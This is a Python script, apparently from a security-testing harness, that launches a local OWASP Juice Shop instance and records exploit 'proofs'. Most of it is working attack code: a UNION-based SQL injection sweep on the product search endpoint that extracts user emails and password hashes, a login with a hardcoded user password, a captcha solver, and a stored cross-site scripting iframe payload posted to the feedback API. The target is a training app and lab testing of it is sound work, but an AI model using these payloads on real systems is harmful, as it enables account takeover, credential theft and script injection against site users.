"""Fourth retry: J24 wider UNION sweep, J03 precedence-aware captcha."""
import json, os, re, sqlite3, sys
from urllib.parse import quote
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from manual_proofs import req, jreq, start, stop, wait_ready

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PROOFS = json.load(open(os.path.join(HERE, "proofs", "proofs.json")))


def rec(pid, app, desc, ok, evidence):
    PROOFS[pid] = {"app": app, "description": desc, "result": "pass" if ok else "fail",
                   "evidence": str(evidence)[:400]}
    print(f"[{'PASS' if ok else 'FAIL'}] {pid}: {desc} :: {str(evidence)[:240]}")


def solve_captcha(q):
    if not re.fullmatch(r"[\d+\-*/ ]+", q or ""):
        return None
    return eval(q, {"__builtins__": {}}, {})  # arithmetic only, precedence-aware


def main():
    juice_dir = os.path.join(HERE, "external", "juice-shop")
    # read Products column count from the local sqlite schema (data read)
    ncols_db = None
    for cand in ("data/juiceshop.sqlite", "juiceshop.sqlite"):
        path = os.path.join(juice_dir, cand)
        if os.path.exists(path):
            try:
                db = sqlite3.connect(f"file:{path}?mode=ro", uri=True)
                cols = db.execute("PRAGMA table_info(Products)").fetchall()
                ncols_db = len(cols)
                print("Products columns:", [c[1] for c in cols])
            except Exception as e:
                print("schema read failed:", e)
            break
    proc = start(["node", "build/app"], cwd=juice_dir, env_extra={"NODE_ENV": "production"})
    b = "http://127.0.0.1:3000"
    try:
        wait_ready(b, 240)
        hit = ""
        counts = [ncols_db] if ncols_db else list(range(1, 21))
        for ncols in counts:
            cols = ",".join(["id", "email", "password"] + ["NULL"] * (ncols - 3))
            for prefix in ("')) UNION SELECT ", "' UNION SELECT "):
                p = f"{prefix}{cols} FROM Users--"
                s, _, body = req(b + "/rest/products/search?q=" + quote(p))
                if "admin@juice-sh.op" in body or "$2b$" in body or "$2a$" in body:
                    hit = f"ncols={ncols} payload={p!r} status={s} body={body[:220]}"
                    break
                hit = f"ncols={ncols} prefix={prefix!r} status={s} body={body[:140]}"
            if "admin@juice-sh.op" in hit:
                break
        rec("J24-SQLI-SEARCH", "juice-shop", "SQLi search UNION exfiltrates user rows",
            "admin@juice-sh.op" in hit or "$2" in hit, hit)
        s, _, body = jreq(b + "/rest/user/login",
                          obj={"email": "jim@juice-sh.op", "password": "ncc-1701"})
        tok = json.loads(body).get("authentication", {}).get("token", "") if s == 200 else ""
        payload = "<iframe src=\"javascript:alert('evalxss')\">"
        stored, detail = False, ""
        for attempt in range(4):
            s, _, cap = req(b + "/rest/captcha")
            capd = json.loads(cap) if s == 200 else {}
            answer = solve_captcha(str(capd.get("captcha", "")))
            s, _, body = jreq(b + "/api/Feedbacks",
                              obj={"comment": payload, "rating": 5,
                                   "captchaId": capd.get("captchaId"), "captcha": answer},
                              headers={"Authorization": f"Bearer {tok}"})
            s2, _, listing = req(b + "/api/Feedbacks")
            stored = "evalxss" in listing
            detail = f"attempt={attempt} q={capd.get('captcha')!r} ans={answer!r} post={s} body={body[:120]}"
            if stored:
                break
        rec("J03-STORED-XSS", "juice-shop", "Feedback payload stored unescaped (authed, captcha-solved)",
            stored, detail)
    finally:
        stop(proc)
    json.dump(PROOFS, open(os.path.join(HERE, "proofs", "proofs.json"), "w"), indent=2)
    passed = sum(1 for v in PROOFS.values() if v["result"] == "pass")
    print(f"Proofs now: {passed}/{len(PROOFS)} pass")


if __name__ == "__main__":
    main()
